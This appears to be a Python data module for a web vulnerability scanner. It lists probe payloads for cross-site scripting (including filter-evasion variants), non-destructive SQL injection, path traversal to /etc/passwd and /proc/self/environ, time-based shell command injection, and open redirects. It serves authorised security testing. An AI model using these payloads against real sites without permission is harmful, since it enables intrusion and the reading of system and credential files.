"""XSS / SQLi / LFI / command-injection payloads as data (ADR-004 / ADR-016).

No destructive SQL: the only SQL statements here are non-destructive
probers (quotes, boolean predicates, time delays, UNION column bisection).
ADR-004 ships ``--unsafe-destructive`` as a parsed, banner-only flag with no
payload data; the safety grep test scans this package for DROP/DELETE/UPDATE/
TRUNCATE and must stay clean.
"""

from __future__ import annotations

from typing import Final

STORED_MARKER_PREFIX: Final[str] = "XSSTEST_"


def build_stored_payload(marker: str) -> str:
    """Marked stored-XSS probe: the marker makes cleanup/uniqueness auditable."""
    return f"{marker}<script>alert(1)</script>"


# ---- XSS payload classes ----------------------------------------------------

TAG_BREAKOUT: Final[tuple[str, ...]] = (
    "><script>alert(1)</script>",
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    "><img src=x onerror=alert(1)>",
    '"><img src=x onerror=alert(1)>',
    "'><svg onload=alert(1)>",
    "><iframe src=javascript:alert(1)>",
)

EVENT_HANDLER: Final[tuple[str, ...]] = (
    '" onmouseover="alert(1)',
    "' onmouseover='alert(1)",
    '" onfocus="alert(1)',
    "' onfocus='alert(1)",
    '" onpointerover="alert(1)',
)

ATTRIBUTE_ESCAPE: Final[tuple[str, ...]] = (
    '" autofocus onfocus="alert(1)',
    "' autofocus onfocus='alert(1)",
    '"><details open ontoggle=alert(1)>',
)

JS_URL: Final[tuple[str, ...]] = (
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    "javascript:alert(document.domain)",
)

FILTER_EVASION: Final[tuple[str, ...]] = (
    "%3Cscript%3Ealert(1)%3C/script%3E",
    "&#60;script&#62;alert(1)&#60;/script&#62;",
    "<scr<script>ipt>alert(1)</script>",
    "<img src=x onerror=alert(1)//",
    "javascript:alert(1)%00",
    "java\tscript:alert(1)",
    "<svg/onload=alert(1)>",
)

XSS_PAYLOADS: Final[tuple[str, ...]] = (
    *TAG_BREAKOUT,
    *EVENT_HANDLER,
    *ATTRIBUTE_ESCAPE,
    *JS_URL,
    *FILTER_EVASION,
)

# ---- SQLi payloads (non-destructive only) ------------------------------------

SQLI_ERROR_PAYLOADS: Final[tuple[str, ...]] = (
    "'",
    '"',
    "')",
    '")',
    "`",
    "\\",
    "';",
    '";',
)

SQLI_BOOLEAN_TRUE: Final[tuple[str, ...]] = (
    "1=1",
    "AND 1=1",
    "' AND '1'='1",
    '" AND "1"="1',
    "') AND ('1'='1",
)

SQLI_BOOLEAN_FALSE: Final[tuple[str, ...]] = (
    "1=2",
    "AND 1=2",
    "' AND '1'='2",
    '" AND "1"="2',
    "') AND ('1'='2",
)

SQLI_TIME_PAYLOADS: Final[tuple[str, ...]] = (
    "SLEEP(5)",
    "pg_sleep(5)",
    "WAITFOR DELAY '0:0:5'",
    "BENCHMARK(10000000,MD5(1))",
)

SQLI_UNION_ORDER_BY: Final[tuple[str, ...]] = tuple(f"ORDER BY {n}" for n in range(1, 11))

SQLI_UNION_SELECT: Final[tuple[str, ...]] = tuple(
    "UNION SELECT " + ",".join("NULL" for _ in range(n)) for n in range(1, 11)
)

# ---- LFI / traversal ----------------------------------------------------------

LFI_PAYLOADS: Final[tuple[str, ...]] = (
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//etc/passwd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "..\\..\\..\\windows\\win.ini",
    "/etc/passwd",
    "../../../../etc/passwd%00.png",
    "../../../../proc/self/environ",
)

# ---- command injection (time-based only, ADR-018c) ---------------------------

CMDINJ_TIME_PAYLOADS: Final[tuple[str, ...]] = (
    "; sleep 5",
    "| sleep 5",
    "|| sleep 5",
    "&& sleep 5",
    "$(sleep 5)",
    "`sleep 5`",
)

# ---- open redirect ------------------------------------------------------------

OPEN_REDIRECT_ORIGIN: Final[str] = "https://webprobe.invalid/"

OPEN_REDIRECT_PAYLOADS: Final[tuple[str, ...]] = (
    OPEN_REDIRECT_ORIGIN,
    "//webprobe.invalid/",
    "/\\webprobe.invalid/",
    "https://webprobe.invalid@example.com/",
)
